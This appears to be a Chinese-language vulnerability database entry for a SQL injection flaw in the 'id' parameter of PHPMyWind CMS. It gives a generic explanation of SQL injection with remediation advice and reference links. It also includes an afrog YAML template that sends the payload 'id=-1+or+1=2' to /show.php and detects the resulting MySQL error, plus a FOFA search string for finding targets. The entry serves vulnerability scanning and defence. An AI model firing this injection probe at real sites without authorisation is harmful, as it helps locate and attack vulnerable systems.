---
title: 'phpmywind-cms-id-sql-inject: PHPMyWind CMS id 参数 SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: phpmywind cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpmywind-cms-id-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/Ivd86ZdtWUcM-SfeZUK8ygWljOJnUR6zn95wUBJETozNCDmKUHZ-8KTuFd4yyBxx0Sv8KsmG60Kui7Y9qwUdRRFJFyYbQRTsw_rHVBtxXyAj98vMhKBTXYHTew7G
references:
- https://github.com/advisories/GHSA-5mmx-hq97-58f6
- https://www.anquanke.com/post/id/185993
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2014-046472
- https://github.com/gaozhifeng/PHPMyWind/issues/11
- https://github.com/gaozhifeng/PHPMyWind/issues/10
- https://qkl.seebug.org/vuldb/ssvid-94768
- https://security.zone.ci/aliyun/ali_nonvd/263969.html
- https://www.cvedetails.com/cve/CVE-2020-21400/
- https://www.anquanke.com/post/id/173874
---

# phpmywind-cms-id-sql-inject: PHPMyWind CMS id 参数 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ivd86ZdtWUcM-SfeZUK8ygWljOJnUR6zn95wUBJETozNCDmKUHZ-8KTuFd4yyBxx0Sv8KsmG60Kui7Y9qwUdRRFJFyYbQRTsw_rHVBtxXyAj98vMhKBTXYHTew7G) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpmywind cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

所谓SQL注入，就是通过把SQL命令插入到Web表单提交或输入域名或页面请求的查询字符串，最终达到欺骗服务器执行恶意的SQL命令。具体来说，它是利用现有应用程序，将（恶意）的SQL命令注入到后台数据库引擎执行的能力，它可以通过在Web表单中输入（恶意）SQL语句得到一个存在安全漏洞的网站上的数据库，而不是按照设计者意图去执行SQL语句。 造成SQL注入漏洞原因有两个：一个是没有对输入的数据进行过滤（过滤输入），还有一个是没有对发送到数据库的数据进行转义（转义输出）。修补建议建议在代码中对数字类型的参数先进行数字类型变换，然后再代入到SQL查询语句中，这样任何注入行为都不能成功。并且考虑过滤一些参数，比如get参数和post参数中对于SQL语言查询的部分。所以防范的时候需要对用户的输入进行检查。特别式一些特殊字符，比如单引号，双引号，分号，逗号，冒号，连接号等进行转换或者过滤。fofa: "PHPMyWind"

## PoC

```yaml
id: phpmywind-cms-id-sql-inject

info:
  name: PHPMyWind CMS id 参数 SQL 注入漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |-
    所谓SQL注入，就是通过把SQL命令插入到Web表单提交或输入域名或页面请求的查询字符串，最终达到欺骗服务器执行恶意的SQL命令。具体来说，它是利用现有应用程序，将（恶意）的SQL命令注入到后台数据库引擎执行的能力，它可以通过在Web表单中输入（恶意）SQL语句得到一个存在安全漏洞的网站上的数据库，而不是按照设计者意图去执行SQL语句。 造成SQL注入漏洞原因有两个：一个是没有对输入的数据进行过滤（过滤输入），还有一个是没有对发送到数据库的数据进行转义（转义输出）。
    修补建议
    建议在代码中对数字类型的参数先进行数字类型变换，然后再代入到SQL查询语句中，这样任何注入行为都不能成功。并且考虑过滤一些参数，比如get参数和post参数中对于SQL语言查询的部分。
    所以防范的时候需要对用户的输入进行检查。特别式一些特殊字符，比如单引号，双引号，分号，逗号，冒号，连接号等进行转换或者过滤。
    fofa: "PHPMyWind"
  tags: phpmywind,sqli
  created: 2023/10/13

rules:
  r0:
    request:
      method: GET
      path: /show.php?id=-1+or+1=2
    expression: response.status == 200 && response.body.bcontains(b'PHPMyWind安全警告：MySql Error！') && response.body.bcontains(b'错误文件</strong>：/show.php') && response.headers["content-type"].contains("text/html")
expression: r0()
```

独立文件：[`pocs/2025/2025_phpmywind-cms-id-sql-inject-phpmywind-cms-id-参数-sql-注入漏洞.yaml`](../../pocs/2025/2025_phpmywind-cms-id-sql-inject-phpmywind-cms-id-参数-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpmywind-cms-id-sql-inject.yaml
- https://github.com/advisories/GHSA-5mmx-hq97-58f6
- https://www.anquanke.com/post/id/185993
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2014-046472
- https://github.com/gaozhifeng/PHPMyWind/issues/11
- https://github.com/gaozhifeng/PHPMyWind/issues/10
- https://qkl.seebug.org/vuldb/ssvid-94768
- https://security.zone.ci/aliyun/ali_nonvd/263969.html
- https://www.cvedetails.com/cve/CVE-2020-21400/
- https://www.anquanke.com/post/id/173874
